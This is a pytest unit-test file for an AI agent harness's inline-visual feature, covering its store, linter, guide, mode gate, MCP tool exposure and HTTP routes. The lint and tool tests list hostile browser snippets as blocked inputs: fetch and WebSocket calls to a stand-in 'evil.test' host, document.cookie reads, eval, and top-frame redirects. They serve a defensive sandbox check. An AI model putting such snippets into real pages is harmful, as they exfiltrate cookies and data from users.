"""Unit tests for interactive chat visuals (V1 backend: store, lint, guide, gate, tools, MCP, routes)."""
from __future__ import annotations

import asyncio
import json
from pathlib import Path
import re

import pytest

from agentbox.visuals import (
    GUIDE_EXAMPLES,
    MAX_CODE_BYTES,
    MAX_STATE_BYTES,
    MAX_TOTAL_DOC_BYTES,
    VisualError,
    call as call_visual_tool,
    get_global_visual_mode,
    get_guide,
    get_visual,
    get_visual_mode,
    get_visual_version,
    lint_visual,
    list_visuals,
    put_visual_state,
    save_visual,
    set_global_visual_mode,
    set_notifier,
    set_visual_mode,
    visual_tools_enabled,
    wants_visual,
)


class FakeStore:
    """Minimal SessionStore double for unit testing visuals without sqlite."""

    def __init__(self, tmp_path: Path):
        self.path = str(tmp_path / "sessions.sqlite")
        self._sessions: dict[str, dict] = {}

    def add(self, sid: str, *, config: dict | None = None, parent_id: str | None = None):
        self._sessions[sid] = {
            "id": sid,
            "config": dict(config or {}),
            "parent_id": parent_id,
            "messages": [],
            "status": "idle",
        }

    def get(self, sid: str) -> dict:
        if sid not in self._sessions:
            raise KeyError(sid)
        row = self._sessions[sid]
        return {**row, "config": dict(row["config"])}

    def update_config(self, sid: str, config: dict) -> None:
        if sid not in self._sessions:
            raise KeyError(sid)
        self._sessions[sid]["config"] = dict(config)


# ------------------------------------------------------------------ store


def test_store_versions_state_and_notifier(tmp_path: Path):
    store = FakeStore(tmp_path)
    store.add("s1")
    store.add("child1", parent_id="s1")

    events: list[dict] = []
    set_notifier(events.append)
    try:
        v1 = save_visual(
            store,
            "s1",
            title="Normal Distribution",
            code="<svg viewBox='0 0 100 50'><title>Normal</title></svg>",
            libs=[],
            lint={"errors": [], "warnings": []},
            height=300,
        )
        vid = v1["id"]
        assert vid.startswith("vis-")
        assert vid == "vis-1"
        assert v1["version"] == 1
        assert events[-1] == {"kind": "visual.updated", "sessionId": "s1", "id": vid, "version": 1}

        # Child session writes into parent task folder and bumps to v2.
        v2 = save_visual(
            store,
            "child1",
            visual_id=vid,
            title="Normal Distribution v2",
            code="<div><h2>Normal v2</h2></div>",
            libs=[],
            lint={"errors": [], "warnings": []},
            height=380,
        )
        assert v2["version"] == 2
        assert events[-1] == {"kind": "visual.updated", "sessionId": "s1", "id": vid, "version": 2}

        latest = get_visual(store, "s1", vid)
        assert latest["version"] == 2
        assert latest["latestVersion"] == 2
        assert len(latest["versions"]) == 2
        assert latest["versions"][0]["n"] == 1
        assert latest["versions"][0]["version"] == 1
        assert latest["code"] == "<div><h2>Normal v2</h2></div>"

        old = get_visual_version(store, "s1", vid, 1)
        assert old["version"] == 1
        assert "<svg" in old["code"]

        # State round-trip and 16 KiB cap.
        res = put_visual_state(store, "s1", vid, {"mu": 0.5, "sigma": 1.2})
        assert res["ok"] is True
        assert get_visual(store, "s1", vid)["state"] == {"mu": 0.5, "sigma": 1.2}

        with pytest.raises(VisualError) as exc:
            put_visual_state(store, "s1", vid, {"blob": "x" * (MAX_STATE_BYTES + 100)})
        assert exc.value.code == "STATE_TOO_LARGE"
    finally:
        set_notifier(None)


def test_store_legacy_v_id_read_and_update(tmp_path: Path):
    store = FakeStore(tmp_path)
    store.add("s1")

    root = tmp_path / "visuals" / "s1"
    root.mkdir(parents=True, exist_ok=True)
    legacy_record = {
        "id": "v3",
        "versions": [
            {
                "n": 1,
                "title": "Legacy Chart",
                "code": "<svg viewBox='0 0 100 50'><title>Legacy</title></svg>",
                "libs": [],
                "createdAt": 1000.0,
                "lint": {"errors": [], "warnings": []},
            }
        ],
        "state": {},
        "states": {},
    }
    (root / "v3.json").write_text(json.dumps(legacy_record), encoding="utf-8")
    (root / "meta.json").write_text(json.dumps({"seq": 3, "ids": ["v3"]}), encoding="utf-8")

    loaded = get_visual(store, "s1", "v3")
    assert loaded["id"] == "v3"
    assert loaded["version"] == 1
    assert loaded["title"] == "Legacy Chart"
    assert get_visual_version(store, "s1", "v3", 1)["title"] == "Legacy Chart"

    updated = save_visual(
        store,
        "s1",
        visual_id="v3",
        title="Legacy Chart Updated",
        code="<div><h2>Updated</h2></div>",
        libs=[],
        lint={"errors": [], "warnings": []},
    )
    assert updated["id"] == "v3"
    assert updated["version"] == 2
    assert get_visual(store, "s1", "v3")["latestVersion"] == 2
    assert put_visual_state(store, "s1", "v3", {"tab": 1})["ok"] is True

    created = save_visual(
        store,
        "s1",
        title="New Visual",
        code="<div><h2>New</h2></div>",
        libs=[],
        lint={"errors": [], "warnings": []},
    )
    assert created["id"].startswith("vis-")
    assert created["id"] == "vis-4"
    assert created["version"] == 1
    assert [item["id"] for item in list_visuals(store, "s1")] == ["v3", "vis-4"]


def test_store_size_caps_exclude_bf_data_from_code_budget(tmp_path: Path):
    store = FakeStore(tmp_path)
    store.add("s1")

    # Small code + large #bf-data (> 200 KB) must succeed as long as total <= 2 MB.
    big_data = json.dumps([{"i": i, "val": i * 2} for i in range(12_000)])
    assert len(big_data.encode("utf-8")) > MAX_CODE_BYTES
    doc = f'<div><h2>Data</h2><script type="application/json" id="bf-data">{big_data}</script></div>'
    rec = save_visual(store, "s1", title="Big Data", code=doc, libs=[], lint={"errors": [], "warnings": []})
    assert rec["version"] == 1

    # > 200 KB of actual code must fail.
    big_code = "<div>" + ("a" * (MAX_CODE_BYTES + 1024)) + "</div>"
    with pytest.raises(VisualError) as exc:
        save_visual(store, "s1", title="Too Big", code=big_code, libs=[], lint={"errors": [], "warnings": []})
    assert exc.value.code == "CODE_TOO_LARGE"

    # > 2 MB total document must fail even inside #bf-data.
    huge_data = "x" * (MAX_TOTAL_DOC_BYTES + 1024)
    huge_doc = f'<script type="application/json" id="bf-data">"{huge_data}"</script>'
    with pytest.raises(VisualError) as exc2:
        save_visual(store, "s1", title="Too Big Total", code=huge_doc, libs=[], lint={"errors": [], "warnings": []})
    assert exc2.value.code == "DOC_TOO_LARGE"


# ------------------------------------------------------------------ lint


@pytest.mark.parametrize(
    ("rule", "snippet"),
    [
        ("external-url", "<div><img src='https://cdn.example.com/a.png'></div>"),
        ("external-url", "<script src='//cdn.example.com/chart.js'></script>"),
        ("external-script", "<script src='https://unpkg.com/d3'></script>"),
        ("external-link", "<link rel='stylesheet' href='https://fonts.googleapis.com/css?family=Inter'>"),
        ("external-url", "<style>body{background:url(https://evil.test/x.png)}</style><div>x</div>"),
        ("no-fetch", "<div></div><script>fetch('/api/secret')</script>"),
        ("no-xhr", "<div></div><script>const r = new XMLHttpRequest();</script>"),
        ("no-websocket", "<div></div><script>new WebSocket('wss://evil.test')</script>"),
        ("no-eventsource", "<div></div><script>new EventSource('/stream')</script>"),
        ("no-sendbeacon", "<div></div><script>navigator.sendBeacon('/log','1')</script>"),
        ("no-dynamic-import", "<div></div><script>import('https://evil.test/x.js')</script>"),
        ("no-eval", "<div></div><script>eval('1+1')</script>"),
        ("no-new-function", "<div></div><script>new Function('return 1')()</script>"),
        ("no-cookie", "<div></div><script>console.log(document.cookie)</script>"),
        ("no-localstorage", "<div></div><script>localStorage.setItem('a','1')</script>"),
        ("no-parent-top", "<div></div><script>window.top.location='https://x'</script>"),
        ("no-parent-top", "<div></div><script>parent.document.body</script>"),
        ("unknown-lib", "<script src='bf-lib:three'></script><div>hi</div>"),
        ("empty-code", "   "),
    ],
)
def test_lint_blocking_rules(rule: str, snippet: str):
    report = lint_visual(snippet, title="Test")
    rules = {item["rule"] for item in report["errors"]}
    assert rule in rules, f"Expected blocking rule {rule!r}, got {rules!r}"


def test_lint_allows_w3c_svg_xmlns_aliases_and_zero_false_positives_on_guide_examples():
    svg = '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 100 50"><title>Box</title><rect width="80" height="30" fill="var(--bf-accent)"/></svg>'
    report = lint_visual(svg, title="Box")
    assert report["errors"] == []

    # Both bf-lib:chart and bf-lib:chart.js are accepted cleanly.
    alias_rep = lint_visual('<script src="bf-lib:chart.js"></script><canvas id="c"></canvas>', title="Alias Test")
    assert alias_rep["errors"] == []
    assert alias_rep["libs"] == ["chart"]

    # Every working example in GUIDE_EXAMPLES must pass with zero errors AND zero warnings.
    assert set(GUIDE_EXAMPLES) >= {"gaussian", "bar_data", "crcl_ladder", "stack", "sequence", "matrix"}
    for name, code in GUIDE_EXAMPLES.items():
        res = lint_visual(code, title=f"Example: {name}")
        assert res["errors"] == [], f"Example {name!r} had lint errors: {res['errors']}"
        assert res["warnings"] == [], f"Example {name!r} had lint warnings: {res['warnings']}"


def test_lint_warnings_non_blocking():
    code = """
    <style>body { font-family: Georgia, serif; color: #111; background: #fff; border-color: #ccc; }</style>
    <input type="range" min="0" max="10" value="5" />
    <script src="bf-lib:chart"></script>
    <canvas id="c"></canvas>
    <script>new Chart(document.getElementById('c'), {type:'bar', data:{labels:['A'], datasets:[{data:[1]}]}});</script>
    """
    report = lint_visual(code, title="")
    assert report["errors"] == []
    warn_rules = {w["rule"] for w in report["warnings"]}
    assert "missing-title" in warn_rules
    assert "hardcoded-colors" in warn_rules
    assert "font-fallback" in warn_rules
    assert "chart-axis-labels" in warn_rules
    assert "chart-aspect" in warn_rules
    assert "range-label" in warn_rules


def test_lint_round2_warnings_positive_and_negative():
    # small-text: SVG font-size < 11, CSS px < 11, and viewBox > 900 with max font < 14.
    rep_small_svg = lint_visual(
        '<svg viewBox="0 0 720 320"><text font-size="10">Tiny</text></svg>',
        title="Small SVG Text",
    )
    assert rep_small_svg["errors"] == []
    assert any(w["rule"] == "small-text" for w in rep_small_svg["warnings"])

    rep_small_css = lint_visual(
        "<style>.lbl { font-size: 9.5px; }</style><div class='lbl'>Tiny</div>",
        title="Small CSS Text",
    )
    assert rep_small_css["errors"] == []
    assert any(w["rule"] == "small-text" for w in rep_small_css["warnings"])

    rep_shrunk_vb = lint_visual(
        '<svg viewBox="0 0 1200 600"><text font-size="12">Shrunk</text></svg>',
        title="Wide ViewBox Small Text",
    )
    assert rep_shrunk_vb["errors"] == []
    assert any(w["rule"] == "small-text" for w in rep_shrunk_vb["warnings"])

    rep_ok_text = lint_visual(
        '<style>.lbl { font-size: 11.5px; }</style>'
        '<svg viewBox="0 0 720 320"><text font-size="11">Readable</text></svg>',
        title="Readable Text",
    )
    assert all(w["rule"] != "small-text" for w in rep_ok_text["warnings"])

    rep_ok_wide_vb = lint_visual(
        '<svg viewBox="0 0 1200 600"><text font-size="16">Large enough</text></svg>',
        title="Wide ViewBox Large Text",
    )
    assert all(w["rule"] != "small-text" for w in rep_ok_wide_vb["warnings"])

    # chart-aspect: bf-lib:chart without maintainAspectRatio:false vs with it.
    rep_chart_bad = lint_visual(
        '<script src="bf-lib:chart"></script><canvas id="c"></canvas>'
        "<script>new Chart(c,{type:'bar',data:{labels:['A'],datasets:[{data:[1]}]},"
        "options:{responsive:true,scales:{x:{title:{display:true,text:'X'}}}}});</script>",
        title="Square Chart",
    )
    assert rep_chart_bad["errors"] == []
    assert any(w["rule"] == "chart-aspect" for w in rep_chart_bad["warnings"])

    rep_chart_ok = lint_visual(
        '<script src="bf-lib:chart"></script>'
        '<div style="position:relative;height:300px"><canvas id="c"></canvas></div>'
        "<script>new Chart(c,{type:'bar',data:{labels:['A'],datasets:[{data:[1]}]},"
        "options:{responsive:true,maintainAspectRatio:false,scales:{x:{title:{display:true,text:'X'}}}}});</script>",
        title="Sized Chart",
    )
    assert all(w["rule"] != "chart-aspect" for w in rep_chart_ok["warnings"])

    # dense-visual: > 2500 visible chars warns; scripts / #bf-data / styles are excluded.
    dense_body = "<div>" + ("word " * 550) + "</div>"
    rep_dense = lint_visual(dense_body, title="Too Dense")
    assert rep_dense["errors"] == []
    assert any(w["rule"] == "dense-visual" for w in rep_dense["warnings"])

    light_with_data = (
        "<style>.box { padding: 8px; }" + (" /* pad */" * 400) + "</style>"
        '<div class="box">Short label</div>'
        '<script type="application/json" id="bf-data">' + json.dumps([{"v": "x" * 100} for _ in range(40)]) + "</script>"
        "<script>const x = '" + ("y" * 3000) + "';</script>"
    )
    rep_not_dense = lint_visual(light_with_data, title="Short With Data")
    assert all(w["rule"] != "dense-visual" for w in rep_not_dense["warnings"])


def test_guide_diagram_recipe_and_examples():
    from agentbox.visuals.guide import (
        EXAMPLE_BAR_DATA,
        EXAMPLE_MATRIX,
        EXAMPLE_SEQUENCE,
        EXAMPLE_STACK,
        TOPICS,
        _DIAGRAM_RECIPE,
    )

    assert len(_DIAGRAM_RECIPE) <= 2200
    assert len(TOPICS["diagram"]) <= 7000

    for token in ("Paint order", "+ 20", "11 px", "legend", "reduced-motion", "data-bf-tabs"):
        assert token in _DIAGRAM_RECIPE, f"Missing {token!r} in _DIAGRAM_RECIPE"

    recipe_lower = _DIAGRAM_RECIPE.lower()
    assert "pill" not in recipe_lower
    assert "Max 7" not in _DIAGRAM_RECIPE
    for layout in ("stack", "sequence", "matrix", "topology", "timeline"):
        assert layout in recipe_lower, f"Missing layout {layout!r} in _DIAGRAM_RECIPE"

    assert "arch_tabs" not in GUIDE_EXAMPLES
    assert {"stack", "sequence", "matrix"} <= set(GUIDE_EXAMPLES)

    for name, code in (
        ("stack", EXAMPLE_STACK),
        ("sequence", EXAMPLE_SEQUENCE),
        ("matrix", EXAMPLE_MATRIX),
    ):
        assert len(code.encode("utf-8")) <= 1500, f"{name} exceeds 1500 bytes"
        assert "999px" not in code, f"{name} must not use 999px"
        rep = lint_visual(code, title=f"Diagram Example: {name}")
        assert rep["errors"] == [], f"{name} lint errors: {rep['errors']}"
        assert rep["warnings"] == [], f"{name} lint warnings: {rep['warnings']}"

    assert re.search(r"maintainAspectRatio\s*:\s*false", EXAMPLE_BAR_DATA)


def test_guide_round4_paint_order_and_chart_edges():
    from agentbox.visuals.guide import EXAMPLE_BAR_DATA, TOPICS, _DIAGRAM_RECIPE

    assert "Paint order" in _DIAGRAM_RECIPE
    assert len(_DIAGRAM_RECIPE) <= 2200

    chart_topic = TOPICS["chart"]
    assert "padding" in chart_topic
    assert "clip: false" in chart_topic
    assert "layout: { padding: { top: 8, right: 16 } }" in EXAMPLE_BAR_DATA

    rep = lint_visual(EXAMPLE_BAR_DATA, title="Bar Chart Example")
    assert rep["errors"] == []
    assert rep["warnings"] == []


def test_auto_mode_description_and_prompt_hint():
    from agentbox.visuals.tools import PROMPT_HINT, _SHOW_VISUAL_DESCRIPTION

    assert 0 < len(_SHOW_VISUAL_DESCRIPTION) <= 900
    # The hint rides on every turn of a coding CLI: keep it a short mention of the tool, not a rulebook.
    assert 0 < len(PROMPT_HINT) <= 260

    desc = _SHOW_VISUAL_DESCRIPTION.lower()
    for word in ("flow", "architecture", "comparison", "6", "sequence"):
        assert word in desc, f"description missing {word!r}"

    for label, text in (("description", _SHOW_VISUAL_DESCRIPTION), ("hint", PROMPT_HINT)):
        lower = text.lower()
        # Offered, not forced: used when words are hard to follow, the user is stuck, or asks.
        assert "hard to follow" in lower, f"{label} missing 'hard to follow'"
        assert "stuck" in lower, f"{label} missing 'stuck'"
        assert "asks" in lower, f"{label} missing 'asks'"
        assert "markdown" in lower, f"{label} must send tables/text to markdown"
        assert "tables" in lower, f"{label} must mention tables"
        for forced in ("draw with show_visual", "draw when explaining", "2-4 option comparison",
                       "comparison of 2-4", "even if not asked", "asked or not"):
            assert forced not in lower, f"{label} must not force drawing ({forced!r})"


def test_guide_keeps_tables_in_markdown():
    from agentbox.visuals.guide import get_guide

    core = get_guide()["guide"].lower()
    assert "markdown" in core and "tables" in core
    diagram = get_guide(["diagram"])["guide"]
    assert "text-only pros/cons go in a markdown table" in diagram


def test_visual_placement_wording_and_no_fixed_sentence_count():
    from agentbox.visuals.tools import PROMPT_HINT, _SHOW_VISUAL_DESCRIPTION

    for label, text in (("description", _SHOW_VISUAL_DESCRIPTION), ("hint", PROMPT_HINT)):
        lower = text.lower()
        for forbidden in ("2-4 sentences", "2-4 takeaway", "one inline visual"):
            assert forbidden not in lower, f"{label} must not contain {forbidden!r}"
        assert "ascii" in lower, f"{label} missing 'ascii'"
        assert "mermaid" in lower, f"{label} missing 'mermaid'"

    # Placement rules live in the tool description, read only when the agent draws.
    desc = _SHOW_VISUAL_DESCRIPTION.lower()
    assert "right after the paragraph" in desc
    assert "never open" in desc
    assert '"above"' in desc and '"below"' in desc

    assert "only when" not in PROMPT_HINT.lower()
    assert "Never publish externally" in PROMPT_HINT
    assert "id" in _SHOW_VISUAL_DESCRIPTION
    assert "visual_guide" in _SHOW_VISUAL_DESCRIPTION


# ------------------------------------------------------------------ guide & tools


def test_guide_topics_and_tools(tmp_path: Path):
    for topic in ("chart", "diagram", "interactive", "data", "math"):
        res = get_guide([topic])
        assert res["topics"] == [topic]
        assert "data source" in res["guide"].lower() or "nguồn" in res["guide"].lower()

    store = FakeStore(tmp_path)
    store.add("s1")

    # Tool blocks bad code without persisting anything.
    blocked = call_visual_tool(
        store,
        "s1",
        "show_visual",
        {"title": "Bad", "code": "<script>fetch('https://evil.test')</script>"},
    )
    assert "error" in blocked
    assert len(blocked["lint"]["errors"]) >= 1

    # Valid tool call creates v1 and updates to v2.
    code = GUIDE_EXAMPLES["gaussian"]
    created = call_visual_tool(
        store,
        "s1",
        "show_visual",
        {"title": "Gaussian Interactive", "code": code, "height": 340},
    )
    assert "error" not in created
    assert created["id"].startswith("vis-")
    assert created["id"] == "vis-1"
    assert created["version"] == 1
    assert created["lint"]["warnings"] == []

    updated = call_visual_tool(
        store,
        "s1",
        "show_visual",
        {"id": "vis-1", "title": "Gaussian Interactive v2", "code": code, "height": 360},
    )
    assert "error" not in updated
    assert updated["version"] == 2

    guide_call = call_visual_tool(store, "s1", "visual_guide", {"topics": ["chart"]})
    assert guide_call["topics"] == ["chart"]
    assert "bf-lib:chart" in guide_call["guide"]


def test_show_visual_result_place_marker(tmp_path: Path):
    store = FakeStore(tmp_path)
    store.add("s1")

    blocked = call_visual_tool(
        store,
        "s1",
        "show_visual",
        {"title": "Bad", "code": "<script>fetch('https://evil.test')</script>"},
    )
    assert "error" in blocked
    assert "place" not in blocked

    code = GUIDE_EXAMPLES["gaussian"]
    created = call_visual_tool(
        store,
        "s1",
        "show_visual",
        {"title": "Gaussian Interactive", "code": code, "height": 340},
    )
    assert "error" not in created
    vid = created["id"]
    assert f"[[visual:{vid}]]" in created["place"]

    updated = call_visual_tool(
        store,
        "s1",
        "show_visual",
        {"id": vid, "title": "Gaussian Interactive v2", "code": code, "height": 360},
    )
    assert "error" not in updated
    assert updated["version"] == 2
    assert f"[[visual:{vid}]]" in updated["place"]

    second = call_visual_tool(
        store,
        "s1",
        "show_visual",
        {"title": "Second Visual", "code": code},
    )
    assert "error" not in second
    assert second["id"] == "vis-2"
    assert "[[visual:vis-2]]" in second["place"]


# ------------------------------------------------------------------ gate & exposure


@pytest.mark.parametrize(
    "prompt",
    [
        "Vẽ biểu đồ doanh thu theo quý từ Q1 đến Q4",
        "Tạo sơ đồ kiến trúc hệ thống microservices",
        "Minh họa phân phối chuẩn Gaussian với slider chỉnh sigma",
        "Cho tôi bảng so sánh trực quan giữa 3 gói giá",
        "Mô phỏng lãi suất kép theo số năm đầu tư",
        "Plot a chart of monthly active users",
        "Draw an interactive diagram of the TCP handshake",
        "Build a slider widget to visualize CRCL price ladder",
        "Visualize the sorting algorithm step by step",
        "Show me a graph of compound interest over 20 years",
    ],
)
def test_wants_visual_positive_vi_en(prompt: str):
    assert wants_visual(prompt) is True


@pytest.mark.parametrize(
    "prompt",
    [
        "Fix the typo in README.md",
        "Run pytest on tests/unit/test_auth.py",
        "Explain what asyncio.gather does in Python",
        "Refactor the login handler to remove unused imports",
        "Summarize the git diff from the last commit",
        "Sửa lỗi chính tả trong file tài liệu",
        "Chạy lại bộ kiểm thử đơn vị cho backend",
        "Giải thích ngắn gọn sự khác nhau giữa HTTP 401 và 403",
        "Kiểm tra xem nhánh hiện tại có thay đổi chưa commit không",
        "Viết giúp tôi một hàm Python chuẩn hóa số điện thoại",
    ],
)
def test_wants_visual_negative_vi_en(prompt: str):
    assert wants_visual(prompt) is False


def test_gate_modes_and_persistence(tmp_path: Path):
    store = FakeStore(tmp_path)
    store.add("s1")

    # Default is auto.
    assert get_global_visual_mode(store) == "auto"
    assert get_visual_mode(store, "s1") == "auto"
    assert visual_tools_enabled(store, "s1", "Fix the typo in README.md") is True

    # Global off affects sessions without override.
    set_global_visual_mode(store, "off")
    assert get_global_visual_mode(store) == "off"
    assert get_visual_mode(store, "s1") == "off"
    assert visual_tools_enabled(store, "s1", "Plot a chart of revenue") is False

    # Session override to on_request triggers only for visual prompts.
    set_visual_mode(store, "s1", "on_request")
    assert get_visual_mode(store, "s1") == "on_request"
    assert visual_tools_enabled(store, "s1", "Fix the typo in README.md") is False
    assert visual_tools_enabled(store, "s1", "Vẽ biểu đồ doanh thu") is True


def test_mcp_server_and_bridge_exposure(monkeypatch: pytest.MonkeyPatch):
    from agentbox.delegation import mcp_server

    monkeypatch.delenv("BOXFOX_VISUAL_TOOLS", raising=False)
    monkeypatch.delenv("BOXFOX_CANVAS_TOOLS", raising=False)
    monkeypatch.delenv("BOXFOX_DESKTOP_TOOLS", raising=False)

    names_off = [t["name"] for t in mcp_server._current_tools()]
    assert "show_visual" not in names_off
    assert "visual_guide" not in names_off

    async def dummy_call(name, args):
        return {"ok": True}

    blocked_reply = asyncio.run(
        mcp_server.dispatch(
            {"jsonrpc": "2.0", "id": 1, "method": "tools/call", "params": {"name": "show_visual", "arguments": {}}},
            dummy_call,
        )
    )
    assert blocked_reply["error"]["code"] == -32602

    monkeypatch.setenv("BOXFOX_VISUAL_TOOLS", "1")
    names_on = [t["name"] for t in mcp_server._current_tools()]
    assert "show_visual" in names_on
    assert "visual_guide" in names_on

    from agentbox.delegation import mcp_bridge
    from agentbox.delegation.mcp_bridge import Binding, cli_config

    monkeypatch.setattr(mcp_bridge, "_desktop_on", lambda: False)
    binding = Binding("http://127.0.0.1:45555/mcp", "tok-test")

    for cli in ("claude", "codex", "agy", "opencode"):
        args, env = cli_config(cli, [], {"BOXFOX_VISUAL_TOOLS": "1"}, binding, visuals=False)
        assert "BOXFOX_VISUAL_TOOLS" not in env
        assert "show_visual" not in " ".join(args)

    c_args, c_env = cli_config("claude", [], {}, binding, visuals=True)
    assert c_env["BOXFOX_VISUAL_TOOLS"] == "1"
    assert any("mcp__boxfox__show_visual" in a for a in c_args)

    x_args, x_env = cli_config("codex", [], {}, binding, visuals=True)
    assert x_env["BOXFOX_VISUAL_TOOLS"] == "1"
    assert any("BOXFOX_VISUAL_TOOLS" in a for a in x_args)
    assert any("mcp_servers.boxfox.tools.show_visual.approval_mode" in a for a in x_args)

    a_args, a_env = cli_config("agy", [], {}, binding, visuals=True)
    assert a_env["BOXFOX_VISUAL_TOOLS"] == "1"
    acp_cfg = json.loads(a_env["BOXFOX_ACP"])
    assert "show_visual" in acp_cfg["allowTools"]
    acp_mcp = json.loads(a_env["BOXFOX_ACP_MCP"])
    assert {"name": "BOXFOX_VISUAL_TOOLS", "value": "1"} in acp_mcp[0]["env"]

    o_args, o_env = cli_config("opencode", [], {}, binding, version="v1.2.0", visuals=True)
    assert o_env["BOXFOX_VISUAL_TOOLS"] == "1"


def test_visual_prompt_hint_and_claude_artifact_disallow(tmp_path: Path, monkeypatch: pytest.MonkeyPatch):
    from agentbox.delegation import mcp_bridge
    from agentbox.delegation.mcp_bridge import Binding, cli_config
    from agentbox.visuals.tools import PROMPT_HINT
    from test_cli_agents_runner import setup_runner

    assert isinstance(PROMPT_HINT, str) and 0 < len(PROMPT_HINT) <= 450

    monkeypatch.setattr(mcp_bridge, "_desktop_on", lambda: False)
    binding = Binding("http://127.0.0.1:45555/mcp", "tok-test")
    expected_disallowed = ("TodoWrite", "Artifact", "ArtifactComments", "ArtifactData")

    for visuals_flag in (False, True):
        args, _ = cli_config("claude", ["claude", "-p"], {}, binding, visuals=visuals_flag)
        disallowed = args[args.index("--disallowedTools") + 1].split(",")
        for tool in expected_disallowed:
            assert disallowed.count(tool) == 1

        merged_args, _ = cli_config(
            "claude",
            ["claude", "-p", "--disallowedTools", "Bash(git push:*),Bash(gh pr:*)"],
            {},
            binding,
            visuals=visuals_flag,
        )
        merged = merged_args[merged_args.index("--disallowedTools") + 1].split(",")
        assert "Bash(git push:*)" in merged and "Bash(gh pr:*)" in merged
        for tool in expected_disallowed:
            assert merged.count(tool) == 1

    async def scenario():
        runner, runtime, sid = setup_runner(
            tmp_path,
            """
import sys, json
prompt = sys.stdin.read()
print(json.dumps({"type": "result", "subtype": "success", "result": prompt}))
""",
        )
        try:
            # Visual tools on (default auto): PROMPT_HINT is appended.
            await runner.submit(sid, {"prompt": "Plot a chart", "route": {"cli": "claude"}})
            await runtime.tasks[sid]
            prompt_on = runtime.store.get(sid)["messages"][-1]["content"]
            # The fake CLI echoes the prompt through json.dumps, so compare an ASCII-only marker.
            assert "BoxFox has show_visual to draw inline" in prompt_on and "Never publish externally" in prompt_on

            # Visual tools off: PROMPT_HINT is omitted.
            set_visual_mode(runtime.store, sid, "off")
            await runner.submit(sid, {"prompt": "Plot a chart", "route": {"cli": "claude"}})
            await runtime.tasks[sid]
            prompt_off = runtime.store.get(sid)["messages"][-1]["content"]
            assert "BoxFox has show_visual to draw inline" not in prompt_off
        finally:
            await runner.close()
            runtime.store.close()

    asyncio.run(scenario())


# ------------------------------------------------------------------ HTTP routes


def test_visual_http_routes_auth_and_sse(tmp_path: Path, monkeypatch: pytest.MonkeyPatch):
    from app_api_helpers import ADMIN, run_fake

    monkeypatch.setenv("BOXFOX_HARNESS_TOKEN", "visual-test-token")
    auth = {**ADMIN, "Authorization": "Bearer visual-test-token"}

    async def scenario(client, runtime):
        store = runtime.store
        sid = store.create({"role": "main"})["id"]

        # Auth boundary blocks unauthenticated access.
        res_unauth = await client.get(
            f"/api/sessions/{sid}/visual-settings",
            headers={"Host": ADMIN["Host"]},
        )
        assert res_unauth.status == 403

        # Global and session visual settings default to auto and persist.
        res_g = await client.get("/api/agent/visual-settings", headers=auth)
        assert res_g.status == 200
        assert (await res_g.json()) == {"visual": "auto"}

        res_g_put = await client.put("/api/agent/visual-settings", headers=auth, json={"visual": "on_request"})
        assert res_g_put.status == 200
        assert (await res_g_put.json()) == {"visual": "on_request"}

        res_s = await client.get(f"/api/sessions/{sid}/visual-settings", headers=auth)
        assert res_s.status == 200
        assert (await res_s.json()) == {"visual": "on_request"}

        res_s_put = await client.put(f"/api/sessions/{sid}/visual-settings", headers=auth, json={"visual": "auto"})
        assert res_s_put.status == 200
        assert (await res_s_put.json()) == {"visual": "auto"}

        # Save v1 and v2 via tool and read back over HTTP.
        code = GUIDE_EXAMPLES["bar_data"]
        r1 = call_visual_tool(store, sid, "show_visual", {"title": "Bar v1", "code": code})
        assert "error" not in r1
        vid = r1["id"]
        r2 = call_visual_tool(store, sid, "show_visual", {"id": vid, "title": "Bar v2", "code": code})
        assert r2["version"] == 2

        res_get = await client.get(f"/api/sessions/{sid}/visuals/{vid}", headers=auth)
        assert res_get.status == 200
        body = await res_get.json()
        assert body["id"] == vid
        assert body["version"] == 2
        assert body["latestVersion"] == 2
        assert len(body["versions"]) == 2

        res_v1 = await client.get(f"/api/sessions/{sid}/visuals/{vid}/versions/1", headers=auth)
        assert res_v1.status == 200
        assert (await res_v1.json())["title"] == "Bar v1"

        # State PUT & >16 KiB rejection.
        res_state = await client.put(
            f"/api/sessions/{sid}/visuals/{vid}/state",
            headers=auth,
            json={"state": {"selected": "Q3"}, "version": 2},
        )
        assert res_state.status == 200
        assert (await res_state.json())["state"] == {"selected": "Q3"}

        res_big = await client.put(
            f"/api/sessions/{sid}/visuals/{vid}/state",
            headers=auth,
            json={"state": {"big": "a" * (MAX_STATE_BYTES + 200)}},
        )
        assert res_big.status == 413
        assert (await res_big.json())["code"] == "STATE_TOO_LARGE"

    run_fake(tmp_path, scenario)
